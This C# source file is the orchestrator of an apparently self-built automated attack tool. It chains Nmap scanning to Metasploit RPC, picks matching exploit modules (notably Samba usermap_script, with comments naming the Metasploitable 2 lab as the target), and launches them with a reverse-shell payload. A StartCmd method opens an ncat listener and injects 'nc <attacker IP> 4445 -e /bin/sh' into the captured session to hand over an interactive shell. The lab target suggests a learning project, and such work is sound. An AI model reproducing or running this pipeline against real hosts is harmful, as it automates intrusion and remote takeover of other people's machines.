using System;
using System.Collections.Generic;
using System.ComponentModel;
using System.Diagnostics;
using System.Text;
using System.Windows;
using System.Windows.Media.Animation;
using Tempest.ExploitEngine;
using Tempest.ExploitEngine.Metasploit;
using Tempest.ScanningEngine;
using Tempest.ScanningEngine.Nmap;

namespace Tempest.Core
{
    internal class Orchestrator
    {
        private string metasploitUrl;

        private Scanner scanner = new();
        private Exploitter? exploitter;

        private Dictionary<NmapHost, List<Vulnerability>> hostToVulnerabilityMap = [];
        private Dictionary<string, NmapHost> ipToNmapHostMap = [];

        private Dictionary<NmapPort, List<MetasploitModule>> portToMetasploitModulesMap = [];
        private Dictionary<MetasploitModule, MetasploitModuleInfo> metasploitModuleToInfoMap = [];
        private Dictionary<NmapHost, Dictionary<MetasploitModule, ExploitValidationState>> hostToExploitValidationStatusMap = [];

        private string ipAddressOfTheHacker;


        public Orchestrator(string metasploitUrl, string hackerIp)
        {
            this.metasploitUrl = metasploitUrl;
            exploitter = new(metasploitUrl);
            ipAddressOfTheHacker = hackerIp;
        }

        public async Task<Dictionary<NmapHost, List<Vulnerability>>> ScanAsync(string[] ipAddresses)
        {
            hostToVulnerabilityMap = await scanner.StandardScanAsync(ipAddresses);

            ipToNmapHostMap.Clear();
            foreach (var host in hostToVulnerabilityMap.Keys)
            {
                ipToNmapHostMap[host.IpAddress] = host;
            }

            return hostToVulnerabilityMap;
        }

        public async Task<List<(MetasploitModule Module, MetasploitModuleInfo Info)>> FindModulesForHostAsync(NmapHost host)
        {
            var output = new List<(MetasploitModule, MetasploitModuleInfo)>();
            var modules = (HashSet<MetasploitModule>)[];

            foreach (var port in host.OpenPorts)
            {
                var modulesForCpe = await exploitter.FindMetasploitModulesForCpeWithoutInfo(port.Cpe);
                modules.UnionWith(modulesForCpe);
            }

            foreach (var module in modules)
            {
                var info = await exploitter.GetModuleInfoAsync(module);
                output.Add((module, info));
            }
            return output;
        }

        public async Task FindModulesForHostAsync2(NmapHost host)
        {
            foreach (var port in host.OpenPorts)
            {
                if (portToMetasploitModulesMap.ContainsKey(port))
                {
                    continue;
                }
                var modules = await exploitter.FindMetasploitModulesForCpeKeywordsWithoutInfo(port.Cpe);

                foreach (var module in modules)
                {
                    if (metasploitModuleToInfoMap.ContainsKey(module))
                    {
                        continue;
                    }
                    metasploitModuleToInfoMap[module] = await exploitter.GetModuleInfoAsync(module);
                }

                portToMetasploitModulesMap[port] = modules;


            }
        }

        public async Task<List<(MetasploitModule Module, MetasploitModuleInfo Info)>> FindModulesForPortAsync(NmapPort port)
        {
            var output = new List<(MetasploitModule, MetasploitModuleInfo)>();

            if (portToMetasploitModulesMap.ContainsKey(port))
            {
                foreach (var module in portToMetasploitModulesMap[port])
                {
                    output.Add((module, metasploitModuleToInfoMap[module]));
                }

            }
            else
            {
                var modules = await exploitter.FindMetasploitModulesForCpeKeywordsWithoutInfo(port.Cpe);
                foreach (var module in modules)
                {
                    var info = await exploitter.GetModuleInfoAsync(module);
                    output.Add((module, info));
                }
            }
            return output;
        }

        public Task<RpcResult> ExecuteSelectedModuleAsync(NmapHost host, MetasploitModule module, int port)
        {
            var options = new Dictionary<string, string> { ["RHOSTS"] = host.IpAddress, ["RPORT"] = port.ToString() };
            return exploitter!.RunModuleAsync(module, options);
        }

        public async Task<bool> ExecuteModuleAndQueryResults(NmapHost host, NmapPort port, MetasploitModule module)
        {
            var runResults = await ExecuteSelectedModuleAsync(host, module, port.PortNumber);
            var status = await TrackMetasploitModuleRunJob(runResults.JobId, runResults.Uuid);

            return string.Equals(status, "completed", StringComparison.OrdinalIgnoreCase);
        }

        private async Task<string> TrackMetasploitModuleRunJob(int? jobId, string uuid)
        {
            var jobStatus = await exploitter.CheckModuleRunStatusAsync(uuid, []);
            while (string.Equals(jobStatus.Status, "running", StringComparison.OrdinalIgnoreCase) || 
                string.Equals(jobStatus.Status, "ready", StringComparison.OrdinalIgnoreCase))
            {
                await Task.Delay(1000);
                jobStatus = await exploitter.CheckModuleRunStatusAsync(uuid, []);
            }

            return jobStatus.Status;

        }

        public async Task<string> CaptureHostAsync(NmapHost host)
        {
            // fetch exploitation modules required for each vulnerability
            //var vulnerabilityModuleMap = (Dictionary <Vulnerability, List<MetasploitModule>>)[];
            //var vulnerabilities = hostToVulnerabilityMap[host];
            var ports = host.OpenPorts;

            var successful = "";
            foreach (var port in ports)
            {
                var modules = await exploitter.FindMetasploitModulesForCpeWithoutInfo(port.Cpe);
                // Since we need root access, we will filter the modules that can grant us root access
                // For now, we will select Samba, as it works pretty well with Metsploitable 2
                // Later, we will implement a rule-based filtering system to select the best module based on requirement
                var filteredModules = modules.FindAll(m => m.Name.ToLower().Contains("samba"));
                var sambaModule = filteredModules.Find(m => m.Fullname.Equals("exploit/multi/samba/usermap_script"));
                
                if(sambaModule != null)
                {
                    successful = await ExecuteModuleWithReverseShellAsync(sambaModule, host);
                    break;

                }

            }

            return successful; 


        }

        public async Task<string> CaptureHostOnPortAsync(NmapHost host, NmapPort port)
        {
            var exploits = portToMetasploitModulesMap[port];
            var sessionId = "";
            foreach (var exploit in exploits)
            {
                sessionId = await ExecuteModuleWithReverseShellAsync2(exploit, host);
                if (string.IsNullOrEmpty(sessionId))
                {
                    continue;
                }
                break;
            }
            return sessionId;
        }

        private async Task<string> ExecuteModuleWithReverseShellAsync(MetasploitModule module, NmapHost host)
        {
            var options = new Dictionary<string, string>
            {
                { "RHOSTS", host.IpAddress },
                { "LHOST", ipAddressOfTheHacker },
                { "PAYLOAD", "cmd/unix/reverse"  }
            };

            var result = await exploitter.RunModuleAsync(module, options);
            // For now lets wait for 5 seconds to see if the module executed successfully. Later, we will implement a better way to check if the module executed successfully.

            await Task.Delay(5000);
            var sessionId = await exploitter.GetActiveSessionIdAsync();

            if(sessionId == string.Empty)
            {
                throw new Exception("No active session found. The module might have failed to execute.");
            }

            return sessionId;

        }

        private async Task<string> ExecuteModuleWithReverseShellAsync2(MetasploitModule module, NmapHost host)
        {
            var options = new Dictionary<string, string>
            {
                { "RHOSTS", host.IpAddress },
                { "LHOST", ipAddressOfTheHacker },
                { "PAYLOAD", "cmd/unix/reverse"  }
            };

            var result = await exploitter.RunModuleAsync(module, options);
            // For now lets wait for 5 seconds to see if the module executed successfully. Later, we will implement a better way to check if the module executed successfully.

            await Task.Delay(5000);
            var sessionId = await exploitter.GetActiveSessionIdAsync();

            return sessionId;

        }

        public ExploitValidationState GetExploitValidationStatusForHost(NmapHost host, MetasploitModule module)
        {
            if (!hostToExploitValidationStatusMap.ContainsKey(host) || !hostToExploitValidationStatusMap[host].ContainsKey(module))
            {
                return ExploitValidationState.NotValidated;
            }

            return hostToExploitValidationStatusMap[host][module];

        }

        private async Task<bool> StartCmd(string sessionId)
        {
            // The killer method that will start an interactive commandline on the target machine
            var localProxyPort = 4445;  // A free local port to bridge into CMD

            try
            {
                // 1. Fire up a native Windows CMD window executing Ncat to listen for our loopback bridge
                var cmdSettings = new ProcessStartInfo
                {
                    FileName = "cmd.exe",
                    // "/c" runs the command and tells CMD to open up natively running ncat
                    Arguments = $"/c ncat.exe -C -lvp {localProxyPort}",
                    CreateNoWindow = false,
                    UseShellExecute = true
                };
                Process.Start(cmdSettings);

                // Give the Windows CMD window 1 second to spin up its listener socket
                await Task.Delay(1000);

                // 2. Command Metasploitable 2 (via our Metasploit RPC) to duplicate its connection to our port
                // Since it's Linux, we use a simple Netcat pipe wrapper natively installed on Metasploitable 2
                var pivotCommand = $"nc {ipAddressOfTheHacker} {localProxyPort} -e /bin/sh\n";

                var result = await exploitter.WriteSessionCommandAsync(sessionId, pivotCommand);
                return result;

                //MessageBox.Show("Native Windows CMD Terminal spawned successfully!", "Success", MessageBoxButtons.OK, MessageBoxIcon.Information);
            }
            catch (Exception ex)
            {
                throw new Exception($"Failed to start native Windows CMD terminal: {ex.Message}");
            }
        }

        public async Task<string> CaptureHostUsingIpAsync(string ip)
        {
             
            return await CaptureHostAsync(ipToNmapHostMap[ip]);

        }

 

        public async Task<bool> SendCommandToSessionAsync(string sessionId, string command)
        {
            return await exploitter.WriteSessionCommandAsync(sessionId, command);
        }

        public async Task<string> ReadCommandFromSessionAsync(string sessionId)
        {
            return await exploitter.ReadSessionCommandAsync(sessionId);
        }
         


    }
}
